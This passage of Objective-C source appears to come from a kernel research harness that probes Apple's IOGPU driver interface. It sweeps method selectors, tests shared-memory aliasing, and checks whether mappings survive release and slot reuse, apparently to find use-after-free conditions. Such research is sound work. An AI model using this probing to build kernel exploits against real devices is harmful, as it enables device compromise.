        }
        uint64_t s42In[2] = { (uint64_t)liveSid, g28a[1] }, s42Out[2] = {0};
        uint32_t s42Cnt = 2;
        kern_return_t kr42 = io->callMethod(gpuConn, 42, s42In, 2, NULL, 0, s42Out, &s42Cnt, NULL, NULL);
        uint8_t s8In[96] = {0}, s8Out[128] = {0};
        if (liveSid) memcpy(s8In, &liveSid, sizeof(liveSid));
        size_t s8OutSz = sizeof(s8Out);
        kern_return_t kr8 = io->callMethod(gpuConn, 8, NULL, 0, s8In, sizeof(s8In), NULL, NULL, s8Out, &s8OutSz);
        uint64_t s8q0 = 0, s8q1 = 0;
        memcpy(&s8q0, s8Out, 8);
        memcpy(&s8q1, s8Out + 8, 8);
        [report appendFormat:@"  IOGPU detail: sel12=[%@] sel42=0x%x[%llu,%llu] sel8=0x%x(sz=%zu,[0x%llx,0x%llx])\n",
         [s12Res componentsJoinedByString:@"; "], kr42, s42Out[0], s42Out[1], kr8, s8OutSz, s8q0, s8q1];

        // Inspect sel[12] returned VM region, IOSurface backing correlation, bogus sid, and sel[41] release behavior
        if (liveSurf) {
            uint64_t s12Probe[2] = { (uint64_t)liveSid, 0 };
            uint64_t s12Out[2] = {0};
            size_t s12Sz = sizeof(s12Out);
            kern_return_t s12Kr = io->callMethod(gpuConn, 12, s12Probe, 2, NULL, 0, NULL, NULL, s12Out, &s12Sz);
            NSString *vmDesc = @"unmapped";
            NSString *aliasDesc = @"n/a";
            NSString *post41Desc = @"n/a";
            if (s12Kr == KERN_SUCCESS && s12Out[0] != 0) {
                vm_address_t rAddr = (vm_address_t)s12Out[0];
                vm_size_t rSz = 0;
                vm_region_extended_info_data_t rInfo = {0};
                mach_msg_type_number_t rCnt = VM_REGION_EXTENDED_INFO_COUNT;
                mach_port_t rObj = MACH_PORT_NULL;
                kern_return_t rKr = vm_region_64(mach_task_self(), &rAddr, &rSz, VM_REGION_EXTENDED_INFO,
                                                 (vm_region_info_t)&rInfo, &rCnt, &rObj);
                if (rObj != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), rObj);
                vm_address_t bAddr = (vm_address_t)s12Out[0];
                vm_size_t bSz = 0;
                vm_region_basic_info_data_64_t bInfo = {0};
                mach_msg_type_number_t bCnt = VM_REGION_BASIC_INFO_COUNT_64;
                mach_port_t bObj = MACH_PORT_NULL;
                vm_region_64(mach_task_self(), &bAddr, &bSz, VM_REGION_BASIC_INFO_64,
                             (vm_region_info_t)&bInfo, &bCnt, &bObj);
                if (bObj != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), bObj);
                vm_address_t tAddr = (vm_address_t)s12Out[0];
                vm_size_t tSz = 0;
                vm_region_top_info_data_t tInfo = {0};
                mach_msg_type_number_t tCnt = VM_REGION_TOP_INFO_COUNT;
                mach_port_t tObj = MACH_PORT_NULL;
                vm_region_64(mach_task_self(), &tAddr, &tSz, VM_REGION_TOP_INFO,
                             (vm_region_info_t)&tInfo, &tCnt, &tObj);
                if (tObj != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), tObj);
                if (rKr == KERN_SUCCESS) {
                    vmDesc = [NSString stringWithFormat:@"addr=0x%llx sz=0x%llx prot=0x%x/0x%x sm=%u ext=%u ref=%u res=%u tag=%u obj=0x%x",
                              (unsigned long long)rAddr, (unsigned long long)rSz,
                              rInfo.protection, bInfo.max_protection, (unsigned)rInfo.share_mode,
                              (unsigned)rInfo.external_pager, (unsigned)rInfo.ref_count, (unsigned)rInfo.pages_resident,
                              (unsigned)rInfo.user_tag, (unsigned)tInfo.obj_id];
                    if ((rInfo.protection & VM_PROT_READ) && rAddr == (vm_address_t)s12Out[0]) {
                        IOSurfaceLock(liveSurf, 0, NULL);
                        uint8_t *surfPtr = (uint8_t *)IOSurfaceGetBaseAddress(liveSurf);
                        uint8_t origS0 = surfPtr ? surfPtr[0] : 0;
                        uint8_t origS1 = surfPtr ? surfPtr[1] : 0;
                        vm_address_t gpuAddr = (vm_address_t)s12Out[0];
                        uint8_t preG0 = 0;
                        KPSafeReadU8(gpuAddr, 0, &preG0);
                        if (surfPtr) surfPtr[0] = 0xA7;
                        uint8_t postG0 = 0;
                        KPSafeReadU8(gpuAddr, 0, &postG0);
                        uint8_t postS1 = origS1;
                        if (rInfo.protection & VM_PROT_WRITE) {
                            KPSafeWriteU8(gpuAddr, 1, 0x5C);
                            postS1 = surfPtr ? surfPtr[1] : 0;
                            KPSafeWriteU8(gpuAddr, 1, 0);
                        }
                        if (surfPtr) {
                            surfPtr[0] = origS0;
                            surfPtr[1] = origS1;
                        }
                        IOSurfaceUnlock(liveSurf, 0, NULL);
                        aliasDesc = [NSString stringWithFormat:@"g0=(0x%02x->0x%02x) s1=0x%02x(%s)",
                                     preG0, postG0, postS1,
                                     (postG0 == 0xA7 || postS1 == 0x5C) ? "SHARED_SURF" : "SEPARATE_BUF"];
                    }
                } else {
                    vmDesc = [NSString stringWithFormat:@"vm_region_err=0x%x", rKr];
                }
                uint64_t relH = s12Out[1];
                uint64_t relLo = (s12Out[1] & 0xffffffffULL);
                uint64_t relHi = (s12Out[1] >> 32);
                uint64_t relPair[2] = { s12Out[1], 0 };
                kern_return_t k41h = io->callMethod(gpuConn, 41, &relH, 1, NULL, 0, NULL, NULL, NULL, NULL);
                kern_return_t k41lo = io->callMethod(gpuConn, 41, &relLo, 1, NULL, 0, NULL, NULL, NULL, NULL);
                kern_return_t k41hi = io->callMethod(gpuConn, 41, &relHi, 1, NULL, 0, NULL, NULL, NULL, NULL);
                kern_return_t k41p = io->callMethod(gpuConn, 41, relPair, 2, NULL, 0, NULL, NULL, NULL, NULL);
                uint64_t s42Gpu[2] = { s12Out[1], g28a[1] }, s42GpuOut[2] = {0}; uint32_t s42GpuCnt = 2;
                kern_return_t kr42Gpu = io->callMethod(gpuConn, 42, s42Gpu, 2, NULL, 0, s42GpuOut, &s42GpuCnt, NULL, NULL);
                uint8_t s8GpuIn[96] = {0}, s8GpuOut[128] = {0};
                memcpy(s8GpuIn, &s12Out[1], sizeof(uint64_t));
                memcpy(s8GpuIn + 8, &g28a[1], sizeof(uint64_t));
                size_t s8GpuSz = sizeof(s8GpuOut);
                kern_return_t kr8Gpu = io->callMethod(gpuConn, 8, NULL, 0, s8GpuIn, sizeof(s8GpuIn), NULL, NULL, s8GpuOut, &s8GpuSz);
                vm_address_t pAddr = (vm_address_t)s12Out[0];
                vm_size_t pSz = 0;
                vm_region_basic_info_data_64_t pInfo = {0};
                mach_msg_type_number_t pCnt = VM_REGION_BASIC_INFO_COUNT_64;
                mach_port_t pObj = MACH_PORT_NULL;
                kern_return_t pKr = vm_region_64(mach_task_self(), &pAddr, &pSz, VM_REGION_BASIC_INFO_64,
                                                 (vm_region_info_t)&pInfo, &pCnt, &pObj);
                if (pObj != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), pObj);
                post41Desc = [NSString stringWithFormat:@"k41(full=0x%x,lo=0x%x,hi=0x%x,2sc=0x%x) s42g=0x%x s8g=0x%x vmAfter=(kr=0x%x,addr=0x%llx,sz=0x%llx)",
                              k41h, k41lo, k41hi, k41p, kr42Gpu, kr8Gpu, pKr, (unsigned long long)pAddr, (unsigned long long)pSz];
                KPReleaseIOGPUShmem(io, gpuConn, (vm_address_t)s12Out[0], s12Out[1], 0x4000, tInfo.obj_id);
            }
            uint64_t bogusArgs[2] = { 0xdeadbeefULL, 0 };
            uint64_t bogusOut[2] = {0}; size_t bogusSz = sizeof(bogusOut);
            kern_return_t bogusKr = io->callMethod(gpuConn, 12, bogusArgs, 2, NULL, 0, NULL, NULL, bogusOut, &bogusSz);
            [report appendFormat:@"  IOGPU sel12 inspect: kr=0x%x [%@] | alias=%@ | %@ | bogus=0x%x[0x%llx,0x%llx]\n",
             s12Kr, vmDesc, aliasDesc, post41Desc, bogusKr, bogusOut[0], bogusOut[1]];

            // Sweep sel[12] (arg0, arg1) matrix + write fault residency + flag/size boundaries + shmem handle selector correlation
            NSMutableArray<NSString *> *s12Mat = [NSMutableArray array];
            uint64_t matArgs[][2] = { {1, 0}, {1, 1}, {2, 0}, {4, 0}, {16, 0}, {4096, 0}, {16384, 0}, {0x10000, 0} };
            for (size_t mi = 0; mi < sizeof(matArgs) / sizeof(matArgs[0]); mi++) {
                uint64_t mo[2] = {0}; size_t moSz = sizeof(mo);
                kern_return_t mkr = io->callMethod(gpuConn, 12, matArgs[mi], 2, NULL, 0, NULL, NULL, mo, &moSz);
                if (mkr == KERN_SUCCESS && mo[0] != 0) {
                    vm_address_t ma = (vm_address_t)mo[0]; vm_size_t msz = 0;
                    vm_region_extended_info_data_t miPre = {0}, miPost = {0};
                    mach_msg_type_number_t mc = VM_REGION_EXTENDED_INFO_COUNT;
                    mach_port_t mObj = MACH_PORT_NULL;
                    vm_region_64(mach_task_self(), &ma, &msz, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&miPre, &mc, &mObj);
                    if (mObj != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), mObj);
                    if ((miPre.protection & (VM_PROT_READ | VM_PROT_WRITE)) == (VM_PROT_READ | VM_PROT_WRITE)) {
                        KPSafeWriteU8((vm_address_t)mo[0], 0, 0x5E);
                    }
                    ma = (vm_address_t)mo[0]; msz = 0; mc = VM_REGION_EXTENDED_INFO_COUNT; mObj = MACH_PORT_NULL;
                    vm_region_64(mach_task_self(), &ma, &msz, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&miPost, &mc, &mObj);
                    if (mObj != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), mObj);
                    uint32_t matObj = 0;
                    KPQueryRegionTopObjID((vm_address_t)mo[0], &matObj, NULL);
                    [s12Mat addObject:[NSString stringWithFormat:@"(0x%llx,%llu)->sz=0x%llx,res=%u->%u,h=0x%llx",
                                       matArgs[mi][0], matArgs[mi][1], (unsigned long long)msz,
                                       (unsigned)miPre.pages_resident, (unsigned)miPost.pages_resident, mo[1]]];
                    vm_size_t matReqSz = (matArgs[mi][0] >= 0x4000) ? (vm_size_t)matArgs[mi][0] : 0x4000;
                    KPReleaseIOGPUShmem(io, gpuConn, (vm_address_t)mo[0], mo[1], matReqSz, matObj);
                } else {
                    [s12Mat addObject:[NSString stringWithFormat:@"(0x%llx,%llu)->0x%x", matArgs[mi][0], matArgs[mi][1], mkr]];
                }
            }

            NSMutableArray<NSString *> *s12Flags = [NSMutableArray array];
            uint64_t flagArgs[][2] = {
                {0x4000, 0}, {0x4000, 1}, {0x4000, 2}, {0x4000, 3}, {0x4000, 4}, {0x4000, 8}, {0x4000, 16},
                {0x100000, 0}, {0x1000000, 0}, {0x7fffffff, 0}, {0xffffffff, 0}
            };
            for (size_t fi = 0; fi < sizeof(flagArgs) / sizeof(flagArgs[0]); fi++) {
                uint64_t fo[2] = {0}; size_t foSz = sizeof(fo);
                kern_return_t fkr = io->callMethod(gpuConn, 12, flagArgs[fi], 2, NULL, 0, NULL, NULL, fo, &foSz);
                if (fkr == KERN_SUCCESS && fo[0] != 0) {
                    vm_address_t fa = (vm_address_t)fo[0]; vm_size_t fsz = 0;
                    vm_region_extended_info_data_t finfo = {0};
                    mach_msg_type_number_t fc = VM_REGION_EXTENDED_INFO_COUNT;
                    mach_port_t fObj = MACH_PORT_NULL;
                    vm_region_64(mach_task_self(), &fa, &fsz, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&finfo, &fc, &fObj);
                    if (fObj != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), fObj);
                    uint32_t flagObj = 0;
                    KPQueryRegionTopObjID((vm_address_t)fo[0], &flagObj, NULL);
                    [s12Flags addObject:[NSString stringWithFormat:@"(0x%llx,%llu)->sz=0x%llx,p=0x%x,sm=%u,ref=%u,h=0x%llx",
                                         flagArgs[fi][0], flagArgs[fi][1], (unsigned long long)fsz,
                                         finfo.protection, (unsigned)finfo.share_mode, (unsigned)finfo.ref_count, fo[1]]];
                    KPReleaseIOGPUShmem(io, gpuConn, (vm_address_t)fo[0], fo[1], (vm_size_t)flagArgs[fi][0], flagObj);
                } else {
                    [s12Flags addObject:[NSString stringWithFormat:@"(0x%llx,%llu)->0x%x", flagArgs[fi][0], flagArgs[fi][1], fkr]];
                }
            }

            NSMutableArray<NSString *> *shmemSelHits = [NSMutableArray array];
            uint64_t shProbeArgs[2] = { 0x4000, 0 }, shProbeOut[2] = {0};
            size_t shProbeSz = sizeof(shProbeOut);
            if (io->callMethod(gpuConn, 12, shProbeArgs, 2, NULL, 0, NULL, NULL, shProbeOut, &shProbeSz) == KERN_SUCCESS && shProbeOut[0]) {
                uint64_t shFull = shProbeOut[1];
                uint64_t shIdx = (shFull >> 32);
                vm_address_t sa = (vm_address_t)shProbeOut[0]; vm_size_t ssz = 0;
                vm_region_extended_info_data_t si0 = {0};
                mach_msg_type_number_t sc0 = VM_REGION_EXTENDED_INFO_COUNT;
                mach_port_t so0 = MACH_PORT_NULL;
                vm_region_64(mach_task_self(), &sa, &ssz, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&si0, &sc0, &so0);
                if (so0 != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), so0);
                uint32_t shPreObj = 0;
                KPQueryRegionTopObjID((vm_address_t)shProbeOut[0], &shPreObj, NULL);
                uint32_t lastRef = si0.ref_count;
                BOOL unmappedBySel13 = NO;
                for (uint32_t sel = 0; sel <= 55; sel++) {
                    if (sel == 12 || sel == 28) continue;
                    uint64_t try1[2] = { shFull, 0 };
                    uint64_t try2[2] = { shIdx, 0 };
                    uint64_t ob[2] = {0}; uint32_t oc = 2;
                    kern_return_t rFull1 = io->callMethod(gpuConn, sel, &shFull, 1, NULL, 0, NULL, NULL, NULL, NULL);
                    kern_return_t rIdx1 = io->callMethod(gpuConn, sel, &shIdx, 1, NULL, 0, NULL, NULL, NULL, NULL);
                    kern_return_t rFull2 = io->callMethod(gpuConn, sel, try1, 2, NULL, 0, ob, &oc, NULL, NULL);
                    kern_return_t rIdx2 = io->callMethod(gpuConn, sel, try2, 2, NULL, 0, NULL, NULL, NULL, NULL);
                    if (sel == 13 && (rFull1 == KERN_SUCCESS || rIdx1 == KERN_SUCCESS || rFull2 == KERN_SUCCESS || rIdx2 == KERN_SUCCESS)) {
                        unmappedBySel13 = YES;
                    }
                    BOOL interesting = (rFull1 != (kern_return_t)0xe00002c7 && rFull1 != (kern_return_t)0xe00002c2) ||
                                       (rIdx1 != (kern_return_t)0xe00002c7 && rIdx1 != (kern_return_t)0xe00002c2) ||
                                       (rFull2 != (kern_return_t)0xe00002c7 && rFull2 != (kern_return_t)0xe00002c2) ||
                                       (rIdx2 != (kern_return_t)0xe00002c7 && rIdx2 != (kern_return_t)0xe00002c2);
                    if (interesting) {
                        vm_address_t sa2 = (vm_address_t)shProbeOut[0]; vm_size_t ssz2 = 0;
                        vm_region_extended_info_data_t si2 = {0};
                        mach_msg_type_number_t sc2 = VM_REGION_EXTENDED_INFO_COUNT;
                        mach_port_t so2 = MACH_PORT_NULL;
                        kern_return_t q2 = vm_region_64(mach_task_self(), &sa2, &ssz2, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&si2, &sc2, &so2);
                        if (so2 != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), so2);
                        uint32_t shCurObj = 0;
                        BOOL sameObj = KPQueryRegionTopObjID((vm_address_t)shProbeOut[0], &shCurObj, NULL) && (shCurObj == shPreObj);
                        BOOL exact = (q2 == KERN_SUCCESS && sa2 == (vm_address_t)shProbeOut[0] && sameObj);
                        [shmemSelHits addObject:[NSString stringWithFormat:@"%u(f1=0x%x,i1=0x%x,f2=0x%x,i2=0x%x,ex=%d,ref=%u->%u,vm=0x%x)",
                                                 sel, rFull1, rIdx1, rFull2, rIdx2, (int)exact,
                                                 (unsigned)lastRef, (unsigned)(exact ? si2.ref_count : 0), q2]];
                        if (exact) lastRef = si2.ref_count;
                    }
                }
                if (!unmappedBySel13 && sa == (vm_address_t)shProbeOut[0]) KPDeallocateIfSameObj(sa, 0x4000, shPreObj);
            }

            NSString *closeSurv = @"skip";
            kp_io_connect_t gpuConn2 = 0;
            if (io->serviceOpen(gpuSvc, mach_task_self(), 1, &gpuConn2) == KERN_SUCCESS && gpuConn2) {
                uint64_t cArgs[2] = { 1, 0 }, cOut[2] = {0}; size_t cOutSz = sizeof(cOut);
                kern_return_t cKr = io->callMethod(gpuConn2, 12, cArgs, 2, NULL, 0, NULL, NULL, cOut, &cOutSz);
                uint32_t preCloseRef = 0, preCloseObj = 0;
                if (cKr == KERN_SUCCESS && cOut[0]) {
                    KPSafeWriteU8((vm_address_t)cOut[0], 0, 0xC2);
                    vm_address_t pa = (vm_address_t)cOut[0]; vm_size_t psz = 0;
                    vm_region_extended_info_data_t pi = {0}; mach_msg_type_number_t pc = VM_REGION_EXTENDED_INFO_COUNT; mach_port_t po = MACH_PORT_NULL;
                    vm_region_64(mach_task_self(), &pa, &psz, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&pi, &pc, &po);
                    if (po != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), po);
                    preCloseRef = pi.ref_count;
                    vm_address_t pta = (vm_address_t)cOut[0]; vm_size_t ptsz = 0;
                    vm_region_top_info_data_t pti = {0}; mach_msg_type_number_t ptc = VM_REGION_TOP_INFO_COUNT; mach_port_t pto = MACH_PORT_NULL;
                    vm_region_64(mach_task_self(), &pta, &ptsz, VM_REGION_TOP_INFO, (vm_region_info_t)&pti, &ptc, &pto);
                    if (pto != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), pto);
                    preCloseObj = pti.obj_id;
                }
                io->serviceClose(gpuConn2);
                if (cKr == KERN_SUCCESS && cOut[0]) {
                    vm_address_t ca = (vm_address_t)cOut[0]; vm_size_t csz = 0;
                    vm_region_extended_info_data_t ci = {0};
                    mach_msg_type_number_t cc = VM_REGION_EXTENDED_INFO_COUNT;
                    mach_port_t co = MACH_PORT_NULL;
                    kern_return_t qk = vm_region_64(mach_task_self(), &ca, &csz, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&ci, &cc, &co);
                    if (co != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), co);
                    uint8_t b0 = 0;
                    if (qk == KERN_SUCCESS && ca == (vm_address_t)cOut[0] && (ci.protection & VM_PROT_READ)) {
                        KPSafeReadU8((vm_address_t)cOut[0], 0, &b0);
                    }
                    closeSurv = [NSString stringWithFormat:@"kr=0x%x(addr=0x%llx,sz=0x%llx,ref=%u->%u,obj=0x%x,res=%u,b0=0x%02x)",
                                 qk, (unsigned long long)ca, (unsigned long long)csz,
                                 (unsigned)preCloseRef, (unsigned)ci.ref_count, (unsigned)preCloseObj,
                                 (unsigned)ci.pages_resident, b0];
                    if (qk == KERN_SUCCESS && ca == (vm_address_t)cOut[0] && csz) {
                        KPDeallocateIfSameObj((vm_address_t)cOut[0], 0x4000, preCloseObj);
                    }
                } else {
                    closeSurv = [NSString stringWithFormat:@"s12=0x%x", cKr];
                }
            }
            [report appendFormat:@"  IOGPU sel12 matrix: [%@] | postClose=%@\n",
             [s12Mat componentsJoinedByString:@"; "], closeSurv];
            [report appendFormat:@"  IOGPU sel12 flags/bounds: [%@]\n",
             [s12Flags componentsJoinedByString:@"; "]];
            [report appendFormat:@"  IOGPU shmem sel(0..55): [%@]\n",
             shmemSelHits.count ? [shmemSelHits componentsJoinedByString:@"; "] : @"none"];

            // Deep lifecycle probe for IOGPU sel[12] + sel[13]: alias survival across release & slot reuse
            typedef kern_return_t (*KPSel13MakeMemEntryFn)(vm_map_t, memory_object_size_t *, memory_object_offset_t, vm_prot_t, mach_port_t *, mach_port_t);
            typedef kern_return_t (*KPSel13VmMapFn)(vm_map_t, vm_address_t *, vm_size_t, vm_address_t, int, mach_port_t, vm_offset_t, boolean_t, vm_prot_t, vm_prot_t, vm_inherit_t);
            KPSel13MakeMemEntryFn makeEntryFn = (KPSel13MakeMemEntryFn)dlsym(RTLD_DEFAULT, "mach_make_memory_entry_64");
            KPSel13VmMapFn vmMapFn = (KPSel13VmMapFn)dlsym(RTLD_DEFAULT, "vm_map");
            [KPLog.shared append:@"[iokit.selectors] IOGPU sel13 lifecycle start"];
            uint64_t l12Args[2] = { 0x4000, 0 }, l12Out[2] = {0}; size_t l12Sz = sizeof(l12Out);
            kern_return_t l12Kr = io->callMethod(gpuConn, 12, l12Args, 2, NULL, 0, NULL, NULL, l12Out, &l12Sz);
            if (l12Kr == KERN_SUCCESS && l12Out[0] != 0) {
                uint64_t shId = l12Out[1];
                uint64_t shHi = shId >> 32;
                vm_address_t origVa = (vm_address_t)l12Out[0];
                KPSafeWriteU8(origVa, 0, 0xA5);

                vm_address_t qa = origVa; vm_size_t qsz = 0;
                vm_region_extended_info_data_t qiPre = {0}; mach_msg_type_number_t qc = VM_REGION_EXTENDED_INFO_COUNT; mach_port_t qo = MACH_PORT_NULL;
                kern_return_t qPreKr = vm_region_64(mach_task_self(), &qa, &qsz, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&qiPre, &qc, &qo);
                if (qo != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), qo);
                uint32_t origObjPre = 0;
                BOOL preExact = (qPreKr == KERN_SUCCESS && qa == origVa && KPQueryRegionTopObjID(origVa, &origObjPre, NULL));

                mach_port_t mePort = MACH_PORT_NULL;
                memory_object_size_t meSz = 0x4000;
                kern_return_t meKr = makeEntryFn ? makeEntryFn(mach_task_self(), &meSz, (memory_object_offset_t)origVa, VM_PROT_READ | VM_PROT_WRITE, &mePort, MACH_PORT_NULL) : KERN_INVALID_ARGUMENT;
                vm_address_t mapVa = 0;
                kern_return_t mapKr = (meKr == KERN_SUCCESS && mePort != MACH_PORT_NULL && vmMapFn) ?
                    vmMapFn(mach_task_self(), &mapVa, 0x4000, 0, VM_FLAGS_ANYWHERE, mePort, 0, FALSE, VM_PROT_READ | VM_PROT_WRITE, VM_PROT_READ | VM_PROT_WRITE, VM_INHERIT_NONE) : KERN_INVALID_ARGUMENT;
                uint32_t mapObjPre = 0;
                if (mapKr == KERN_SUCCESS && mapVa) KPQueryRegionTopObjID(mapVa, &mapObjPre, NULL);
                uint8_t mapB0Pre = 0;
                if (mapKr == KERN_SUCCESS && mapVa) KPSafeReadU8(mapVa, 0, &mapB0Pre);

                vm_address_t remVa = 0; vm_prot_t remCur = 0, remMax = 0;
                kern_return_t remKr = vm_remap(mach_task_self(), &remVa, 0x4000, 0, VM_FLAGS_ANYWHERE, mach_task_self(), origVa, FALSE, &remCur, &remMax, VM_INHERIT_NONE);
                uint32_t remObjPre = 0;
                if (remKr == KERN_SUCCESS && remVa) KPQueryRegionTopObjID(remVa, &remObjPre, NULL);
                uint8_t remB0Pre = 0;
                if (remKr == KERN_SUCCESS && remVa) KPSafeReadU8(remVa, 0, &remB0Pre);

                qa = origVa; qsz = 0; qc = VM_REGION_EXTENDED_INFO_COUNT; qo = MACH_PORT_NULL;
                vm_region_extended_info_data_t qiMid = {0};
                vm_region_64(mach_task_self(), &qa, &qsz, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&qiMid, &qc, &qo);
                if (qo != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), qo);

                kern_return_t r13_1 = io->callMethod(gpuConn, 13, &shHi, 1, NULL, 0, NULL, NULL, NULL, NULL);
                qa = origVa; qsz = 0; qc = VM_REGION_EXTENDED_INFO_COUNT; qo = MACH_PORT_NULL;
                vm_region_extended_info_data_t qiPost1 = {0};
                kern_return_t qPost1Kr = vm_region_64(mach_task_self(), &qa, &qsz, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&qiPost1, &qc, &qo);
                if (qo != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), qo);
                uint32_t origObjPost = 0;
                BOOL postExact = (qPost1Kr == KERN_SUCCESS && qa == origVa &&
                                  KPQueryRegionTopObjID(origVa, &origObjPost, NULL) && origObjPost == origObjPre);

                uint8_t mapB0Post = 0, remB0Post = 0;
                uint32_t mapRefPost = 0, remRefPost = 0;
                BOOL mapExactPost = NO, remExactPost = NO;
                if (mapKr == KERN_SUCCESS && mapVa) {
                    vm_address_t ma2 = mapVa; vm_size_t msz2 = 0; vm_region_extended_info_data_t mi2 = {0}; mach_msg_type_number_t mc2 = VM_REGION_EXTENDED_INFO_COUNT; mach_port_t mo2 = MACH_PORT_NULL;
                    kern_return_t mk2 = vm_region_64(mach_task_self(), &ma2, &msz2, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&mi2, &mc2, &mo2);
                    if (mo2 != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), mo2);
                    uint32_t mapObjPost = 0;
                    mapExactPost = (mk2 == KERN_SUCCESS && ma2 == mapVa &&
                                    KPQueryRegionTopObjID(mapVa, &mapObjPost, NULL) && mapObjPost == mapObjPre);
                    mapRefPost = mi2.ref_count;
                    if (mapExactPost && (mi2.protection & VM_PROT_READ)) KPSafeReadU8(mapVa, 0, &mapB0Post);
                    if (mapExactPost && (mi2.protection & VM_PROT_WRITE)) KPSafeWriteU8(mapVa, 1, 0x5B);
                }
                if (remKr == KERN_SUCCESS && remVa) {
                    vm_address_t ra2 = remVa; vm_size_t rsz2 = 0; vm_region_extended_info_data_t ri2 = {0}; mach_msg_type_number_t rc2 = VM_REGION_EXTENDED_INFO_COUNT; mach_port_t ro2 = MACH_PORT_NULL;
                    kern_return_t rk2 = vm_region_64(mach_task_self(), &ra2, &rsz2, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&ri2, &rc2, &ro2);
                    if (ro2 != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), ro2);
                    uint32_t remObjPost = 0;
                    remExactPost = (rk2 == KERN_SUCCESS && ra2 == remVa &&
                                    KPQueryRegionTopObjID(remVa, &remObjPost, NULL) && remObjPost == remObjPre);
                    remRefPost = ri2.ref_count;
                    if (remExactPost && (ri2.protection & VM_PROT_READ)) KPSafeReadU8(remVa, 0, &remB0Post);
                }
                uint8_t mapB1FromRem = 0;
                if (remExactPost && (remCur & VM_PROT_READ)) KPSafeReadU8(remVa, 1, &mapB1FromRem);

                kern_return_t r13_2 = io->callMethod(gpuConn, 13, &shHi, 1, NULL, 0, NULL, NULL, NULL, NULL);
                uint64_t l12ReOut[2] = {0}; size_t l12ReSz = sizeof(l12ReOut);
                kern_return_t l12ReKr = io->callMethod(gpuConn, 12, l12Args, 2, NULL, 0, NULL, NULL, l12ReOut, &l12ReSz);
                uint32_t reObjPre = 0, reRefPre = 0;
                uint8_t reB0 = 0, reB1 = 0, mapB2FromRe = 0, remB2FromRe = 0;
                BOOL reSameMap = NO, reSameRem = NO;
                if (l12ReKr == KERN_SUCCESS && l12ReOut[0]) {
                    vm_address_t reVa = (vm_address_t)l12ReOut[0];
                    vm_address_t rqa = reVa; vm_size_t rqsz = 0;
                    vm_region_extended_info_data_t rqi = {0}; mach_msg_type_number_t rqc = VM_REGION_EXTENDED_INFO_COUNT; mach_port_t rqo = MACH_PORT_NULL;
                    kern_return_t rqkr = vm_region_64(mach_task_self(), &rqa, &rqsz, VM_REGION_EXTENDED_INFO, (vm_region_info_t)&rqi, &rqc, &rqo);
                    if (rqo != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), rqo);
                    if (rqkr == KERN_SUCCESS && rqa == reVa && KPQueryRegionTopObjID(reVa, &reObjPre, NULL)) {
                        reRefPre = rqi.ref_count;
                        reSameMap = (reObjPre == mapObjPre);
                        reSameRem = (reObjPre == remObjPre);
                        if (rqi.protection & VM_PROT_READ) {
                            KPSafeReadU8(reVa, 0, &reB0);
                            KPSafeReadU8(reVa, 1, &reB1);
                        }
                        if (rqi.protection & VM_PROT_WRITE) {
                            KPSafeWriteU8(reVa, 2, 0xD4);
                        }
                        if (mapExactPost && mapVa) {
                            uint32_t curMapObj = 0;
                            if (KPQueryRegionTopObjID(mapVa, &curMapObj, NULL) && curMapObj == mapObjPre) {
                                KPSafeReadU8(mapVa, 2, &mapB2FromRe);
                            } else {
                                mapExactPost = NO;
                            }
                        }
                        if (remExactPost && remVa) {
                            uint32_t curRemObj = 0;
                            if (KPQueryRegionTopObjID(remVa, &curRemObj, NULL) && curRemObj == remObjPre) {
                                KPSafeReadU8(remVa, 2, &remB2FromRe);
                            } else {
                                remExactPost = NO;
                            }
                        }
                    }
                    uint64_t reHi = l12ReOut[1] >> 32;
                    kern_return_t re13Kr = io->callMethod(gpuConn, 13, &reHi, 1, NULL, 0, NULL, NULL, NULL, NULL);
                    if (re13Kr != KERN_SUCCESS) KPDeallocateIfSameObj(reVa, 0x4000, reObjPre);
                }

                [report appendFormat:@"  IOGPU sel13 lifecycle: h=0x%llx(hi=0x%llx) pre=(ex=%d,ref=%u) me=0x%x/map=0x%x(b0=0x%02x) rem=0x%x(b0=0x%02x) midRef=%u | s13=(0x%x,dup=0x%x) postVa=(ex=%d,ref=%u) postAlias=(mapEx=%d,ref=%u,b0=0x%02x | remEx=%d,ref=%u,b0=0x%02x,b1=0x%02x) reuseHi=0x%llx(kr=0x%x,ref=%u,sameObj=%d/%d,b=[0x%02x,0x%02x],b2=%02x/%02x)\n",
                 shId, shHi, (int)preExact, (unsigned)qiPre.ref_count,
                 meKr, mapKr, mapB0Pre, remKr, remB0Pre, (unsigned)qiMid.ref_count,
                 r13_1, r13_2, (int)postExact, (unsigned)(postExact ? qiPost1.ref_count : 0),
                 (int)mapExactPost, (unsigned)mapRefPost, mapB0Post,
                 (int)remExactPost, (unsigned)remRefPost, remB0Post, mapB1FromRem,
                 l12ReKr == KERN_SUCCESS ? (l12ReOut[1] >> 32) : 0ULL, l12ReKr,
                 (unsigned)reRefPre, (int)reSameMap, (int)reSameRem, reB0, reB1, mapB2FromRe, remB2FromRe];

